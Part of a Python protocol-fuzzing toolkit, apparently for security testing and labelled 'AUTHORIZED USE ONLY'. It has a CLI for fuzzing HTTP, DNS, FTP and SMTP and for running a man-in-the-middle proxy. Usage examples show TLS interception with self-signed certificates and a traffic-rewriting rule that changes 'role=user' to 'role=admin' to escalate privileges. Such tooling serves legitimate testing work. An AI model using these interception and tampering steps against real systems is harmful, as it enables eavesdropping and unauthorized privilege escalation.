    tls_certfile: Optional[str] = None,
    tls_keyfile: Optional[str] = None,
    find: Optional[bytes] = None,
    replace: Optional[bytes] = None,
    direction: str = "BOTH",
    log_dir: str = "/tmp/mitm_log",
    duration: int = 60,
) -> None:
    """
    Launch MITMProxy from the CLI.  Optionally install a single find/replace
    rule from command-line arguments; for complex multi-rule setups import
    MITMProxy directly and configure it in Python.
    AUTHORIZED USE ONLY.
    """
    proxy = MITMProxy(
        listen_host="0.0.0.0",
        listen_port=listen_port,
        remote_host=remote_host,
        remote_port=remote_port,
        tls_client=tls_client,
        tls_server=tls_server,
        tls_certfile=tls_certfile,
        tls_keyfile=tls_keyfile,
        log_dir=log_dir,
    )

    if find is not None and replace is not None:
        proxy.add_rule(find, replace, direction=direction, label="cli-rule")
        print(f"[*] Rule: replace {find!r} → {replace!r} ({direction})")

    proxy.start()
    tls_info = ""
    if tls_client:
        tls_info += " TLS↔client"
    if tls_server:
        tls_info += " TLS↔server"
    print(f"[*] MITM proxy{tls_info}: 0.0.0.0:{listen_port} → "
          f"{remote_host}:{remote_port}")
    print(f"[*] Session logs → {log_dir}/")
    print(f"[*] Running for {duration}s  (Ctrl-C to stop early)")
    try:
        time.sleep(duration)
    except KeyboardInterrupt:
        pass
    finally:
        proxy.stop()
    print()
    print(proxy.summary())
    sessions = list(proxy.sessions.values())
    print(f"\n[*] Captured {len(sessions)} session(s):")
    for s in sessions:
        print(f"    sess{s.session_id:04d}  {s.client_addr}  "
              f"C2S {s.c2s_bytes}B  S2C {s.s2c_bytes}B")


def _print_summary(session: "FuzzSession") -> None:
    print(f"\n  Cases: {session.total_cases} | "
          f"Crashes: {session.crashes} | "
          f"Findings: {len(session.findings)}")
    for f in session.findings:
        print(f"  [{f.severity}] {f.vuln_class.name}: {f.description[:80]}")


# ─────────────────────────────────────────────────────────────────────────────
# CLI
# ─────────────────────────────────────────────────────────────────────────────

def main() -> int:
    import argparse
    import sys

    logging.basicConfig(
        level=logging.INFO,
        format="%(asctime)s %(levelname)-8s %(message)s",
        datefmt="%H:%M:%S",
    )

    p = argparse.ArgumentParser(
        description="Protocol-Aware Fuzzing Modules (Forshaw Ch2/Ch3/Ch10)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
EXAMPLES:
  # Fuzz HTTP on port 8080
  %(prog)s http -t 192.168.1.100 -p 8080

  # Fuzz DNS
  %(prog)s dns -t 192.168.1.100

  # Fuzz FTP with anonymous login
  %(prog)s ftp -t 192.168.1.100 -u anonymous -P anon@test.com

  # Fuzz SMTP
  %(prog)s smtp -t 192.168.1.100 -p 25

  # Passive capture proxy (saves seed files, no modification)
  %(prog)s proxy --listen 8888 --remote-host target.local --remote-port 9999

  # Active MITM proxy (inspect + modify traffic, save session logs)
  %(prog)s mitm --listen 8443 --remote-host target.local --remote-port 443 --tls-server

  # MITM with a find/replace rule (e.g. downgrade auth level in C2S traffic)
  %(prog)s mitm --listen 8888 --remote-host target.local --remote-port 9999 \\
                --find 'role=user' --replace 'role=admin' --direction C2S

  # MITM with full TLS stripping (generate self-signed cert automatically)
  %(prog)s mitm --listen 443 --remote-host target.local --remote-port 443 \\
                --tls-client --tls-server --duration 120
        """,
    )
    sub = p.add_subparsers(dest="proto", required=True)

    for proto in ["http", "ftp", "smtp"]:
        sp = sub.add_parser(proto)
        sp.add_argument("-t", "--target",  required=True)
        sp.add_argument("-p", "--port",    type=int,
                        default={"http": 80, "ftp": 21, "smtp": 25}[proto])
        if proto == "ftp":
            sp.add_argument("-u", "--username", default="anonymous")
            sp.add_argument("-P", "--password", default="anon@test.com")
        if proto == "http":
            sp.add_argument("--vhost", default=None)

    sp = sub.add_parser("dns")
    sp.add_argument("-t", "--target", required=True)
    sp.add_argument("-p", "--port",   type=int, default=53)

    sp = sub.add_parser("proxy")
    sp.add_argument("--listen",      type=int, required=True)
    sp.add_argument("--remote-host", required=True)
    sp.add_argument("--remote-port", type=int, required=True)
    sp.add_argument("--seed-dir",    default="/tmp/proto_seeds")
    sp.add_argument("--duration",    type=int, default=60)

    sp = sub.add_parser("mitm",
        help="Active MITM proxy: intercept + modify traffic in both directions")
    sp.add_argument("--listen",      type=int, required=True,
                    help="Local port to listen on")
    sp.add_argument("--remote-host", required=True,
                    help="Real server hostname/IP")
    sp.add_argument("--remote-port", type=int, required=True,
                    help="Real server port")
    sp.add_argument("--tls-client",  action="store_true",
                    help="Terminate TLS from client (present self-signed cert)")
    sp.add_argument("--tls-server",  action="store_true",
                    help="Connect to server over TLS")
    sp.add_argument("--tls-cert",    default=None,
                    help="Path to certfile for client-side TLS (auto-generated if omitted)")
    sp.add_argument("--tls-key",     default=None,
                    help="Path to keyfile for client-side TLS")
    sp.add_argument("--find",        default=None,
                    help="Bytes pattern to find (raw string, e.g. 'role=user')")
    sp.add_argument("--replace",     default=None,
                    help="Replacement bytes (e.g. 'role=admin')")
    sp.add_argument("--direction",   default="BOTH",
                    choices=["C2S", "S2C", "BOTH"],
                    help="Direction for --find/--replace rule")
    sp.add_argument("--log-dir",     default="/tmp/mitm_log",
                    help="Directory to save session logs")
    sp.add_argument("--duration",    type=int, default=60,
                    help="Seconds to run before auto-stopping (0 = forever)")

    args = p.parse_args()

    if args.proto == "http":
        run_http(args.target, args.port, vhost=getattr(args, "vhost", None))
    elif args.proto == "ftp":
        run_ftp(args.target, args.port, args.username, args.password)
    elif args.proto == "smtp":
        run_smtp(args.target, args.port)
    elif args.proto == "dns":
        run_dns(args.target, args.port)
    elif args.proto == "proxy":
        run_proxy(args.listen, args.remote_host, args.remote_port,
                  args.seed_dir, args.duration)
    elif args.proto == "mitm":
        find_b    = args.find.encode()    if args.find    else None
        replace_b = args.replace.encode() if args.replace else None
        dur = args.duration if args.duration > 0 else 2**31
        run_mitm(
            listen_port=args.listen,
            remote_host=args.remote_host,
            remote_port=args.remote_port,
            tls_client=args.tls_client,
            tls_server=args.tls_server,
            tls_certfile=args.tls_cert,
            tls_keyfile=args.tls_key,
            find=find_b,
            replace=replace_b,
            direction=args.direction,
            log_dir=args.log_dir,
            duration=dur,
        )
    return 0


if __name__ == "__main__":
    import sys as _sys
    _sys.exit(main())
